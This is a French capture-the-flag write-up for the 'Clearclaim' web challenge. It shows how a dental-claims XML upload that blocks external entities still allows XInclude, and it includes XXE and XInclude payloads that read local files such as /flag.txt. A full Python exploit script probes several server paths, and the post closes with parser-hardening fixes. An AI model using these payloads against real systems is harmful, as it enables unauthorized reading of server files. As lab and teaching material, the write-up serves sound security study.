---
title: "Hack The Holidays CTF 2026 : Clearclaim (Web, XXE via XInclude)"
description: "L'XXE classique est bloquée, mais XInclude a été oublié."
date: 2026-12-28 21:30:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, xxe, xinclude]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / XML External Entity (XXE) |
| **Difficulté** | Hard (350 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{69ab10efc52c3b1046f077c50a565c8c}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### XXE via XInclude, en contournant « entités externes désactivées »

**Présentation.** Clearclaim est une chambre de compensation pour cabinets dentaires : on téléverse un fichier de réclamation, le serveur le valide et le route. Un mot saute aux yeux : le fichier de réclamation est au format XML. Dès qu'un serveur parse du XML fourni par l'utilisateur, le premier réflexe est XXE (XML External Entity).

**Reconnaissance.** On se connecte à la demo practice et on trouve la fonction d'upload. La validation passe par :

```
POST /api/claims/validate     (multipart, champ "claim" = le fichier XML)
```

Le serveur parse le XML et renvoie un rapport de validation qui réaffiche certains champs (provider, subscriber, remarks). Ce reflet est important : si on arrive à faire injecter le contenu d'un fichier dans un champ affiché, on pourra l'exfiltrer directement dans la réponse.

**Première tentative : XXE classique (et pourquoi elle échoue).** Le payload XXE manuel classique déclare une entité externe et l'utilise dans un champ :

```xml
<?xml version="1.0"?>
<!DOCTYPE claim [ <!ENTITY xxe SYSTEM "file:///flag.txt"> ]>
<claim> ... <remarks>&xxe;</remarks> ... </claim>
```

Ici, ça ne fonctionne pas : le parseur a les entités externes désactivées (bonne pratique partielle contre XXE). L'entité `&xxe;` n'est pas résolue. Beaucoup s'arrêteraient là en concluant « pas de XXE ».

![XXE classique bloqué](/assets/img/posts/hack-the-holidays-2026/clearclaim/fig1_blocked.png){: .shadow .rounded-10 }

**La vulnérabilité : XInclude reste actif.** Désactiver les entités externes ne suffit pas, car un parseur XML offre une autre fonctionnalité d'inclusion de ressources : XInclude. C'est un mécanisme distinct (espace de noms `http://www.w3.org/2001/XInclude`) qui inclut un fichier sans passer par une entité ni un `DOCTYPE`. Si le parseur a XInclude activé (souvent le cas par défaut dans certaines configs, ex. libxml2 / Java), on peut lire un fichier local :

```xml
<claim xmlns:xi="http://www.w3.org/2001/XInclude">
  ...
  <remarks>
    <xi:include href="file:///flag.txt" parse="text"/>
  </remarks>
</claim>
```

`parse="text"` inclut le fichier en tant que texte brut (et non comme du XML à parser), indispensable pour un fichier qui n'est pas du XML, et le contenu de `/flag.txt` est inséré dans `<remarks>`, qui est réaffiché dans le rapport de validation. C'est une variante de XXE (CWE-611) qui contourne la contre-mesure « entités externes désactivées ».

**Capture du flag.** On soumet la réclamation contenant le `xi:include` pointant sur `file:///flag.txt`. Le rapport de validation renvoie le contenu du fichier dans le champ `remarks` :

![Flag exfiltré via XInclude](/assets/img/posts/hack-the-holidays-2026/clearclaim/fig2_flag.png){: .shadow .rounded-10 }

**Flag :** `WEBVERSE{69ab10efc52c3b1046f077c50a565c8c}`

### Exploit final (script A vers Z)

`exploit.py` construit une réclamation valide contenant un `xi:include` vers `file:///flag.txt` (et teste quelques chemins), l'envoie à `/api/claims/validate`, et extrait le flag du rapport.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Clearclaim" (Hack The Holiday's 2026, HARD, 350 pts)
-----------------------------------------------------------------------------
Le portail valide des fichiers de reclamation au format XML. Le parseur a les
ENTITES externes desactivees (les payloads XXE classiques <!ENTITY ... SYSTEM>
sont bloques), MAIS il laisse actif le traitement **XInclude**. On lit donc le
flag via <xi:include href="file:///flag.txt" parse="text"/> : le contenu du
fichier est inline dans le document et renvoye dans le rapport de validation.

Usage : python exploit.py https://<instance>.mystery-challenges...
"""
import sys, re, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
S = requests.Session()

def validate(xml):
    r = S.post(BASE + "/api/claims/validate",
               files={"claim": ("claim.xml", xml.encode(), "text/xml")}, timeout=20)
    return r.status_code, r.text

# XInclude : fonctionne meme quand les entites externes (DOCTYPE/ENTITY) sont
# desactivees, car c'est une fonctionnalite distincte du parseur.
def xinclude(path):
    return (
        '<?xml version="1.0"?>\n'
        '<claim xmlns:xi="http://www.w3.org/2001/XInclude">\n'
        '  <provider>Maple Street Dental</provider>\n'
        '  <subscriber><name>Carla Dominguez</name><memberId>MEM-1001</memberId></subscriber>\n'
        '  <payer>Northwind Dental</payer>\n'
        '  <services><service><code>D0120</code><fee>65.00</fee></service></services>\n'
        '  <remarks><xi:include href="file://' + path + '" parse="text"/></remarks>\n'
        '</claim>'
    )

def main():
    # (facultatif) connexion a la demo practice si requise par le portail
    S.get(BASE + "/portal", timeout=20)

    for path in ["/flag.txt", "/app/flag.txt", "/flag", "/etc/hostname"]:
        code, body = validate(xinclude(path))
        flag = re.search(r"WEBVERSE\{[^}]+\}", body)
        print(f"[*] file://{path:<16} -> {code}  {'FLAG!' if flag else body[:90].strip()[:90]}")
        if flag:
            print("\n[+] FLAG :", flag.group(0)); return
    print("[-] flag non trouve a ces chemins (ajuster).")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** Le portail accepte un fichier XML de réclamation et en réaffiche certains champs dans son rapport de validation. Le parseur bloque les entités externes, ce qui neutralise le payload XXE classique, mais il laisse XInclude actif. On construit donc une réclamation qui inclut, via `<xi:include href="file:///flag.txt" parse="text"/>`, le contenu du fichier flag dans un champ réaffiché (`remarks`). Le serveur lit le fichier, l'insère dans le document, puis renvoie ce champ dans le rapport : le flag apparaît directement dans la réponse.

**La logique derrière le challenge.** La vulnérabilité est une injection XML / XXE (CWE-611), mais le challenge est pédagogique car il montre qu'une contre-mesure incomplète donne un faux sentiment de sécurité. Beaucoup de développeurs « corrigent » XXE en désactivant uniquement les entités externes (`DOCTYPE`/`ENTITY`), en oubliant que le même parseur expose d'autres surfaces d'attaque, ici XInclude, qui permettent exactement la même chose (lecture de fichiers locaux, voire SSRF via `href="http://..."`). Le réflexe « j'ai bloqué les entités, donc je suis protégé contre XXE » est donc faux. La faille est aggravée par le fait que le serveur réaffiche le contenu parsé, transformant une lecture de fichier en exfiltration directe (in-band).

**Comment corriger les failles.** Il faut durcir le parseur XML de façon complète, pas partielle : désactiver le chargement des DTD, les entités générales et de paramètre, et le traitement XInclude (`setXIncludeAware(false)`), et plus largement désactiver la résolution de toute ressource externe (`ACCESS_EXTERNAL_DTD` / `ACCESS_EXTERNAL_SCHEMA` à chaîne vide en Java, `resolve_entities=False` / `no_network=True` avec lxml, etc.). La meilleure approche reste un parseur configuré « secure processing » par défaut, et la validation du document contre un schéma strict n'autorisant que les éléments métier attendus. Enfin, ne jamais réafficher tel quel le contenu parsé d'un document utilisateur, ce qui ferme le canal d'exfiltration in-band même si une inclusion passait malgré tout.

---

*Challenge résolu par **0xR3v3ng3r***
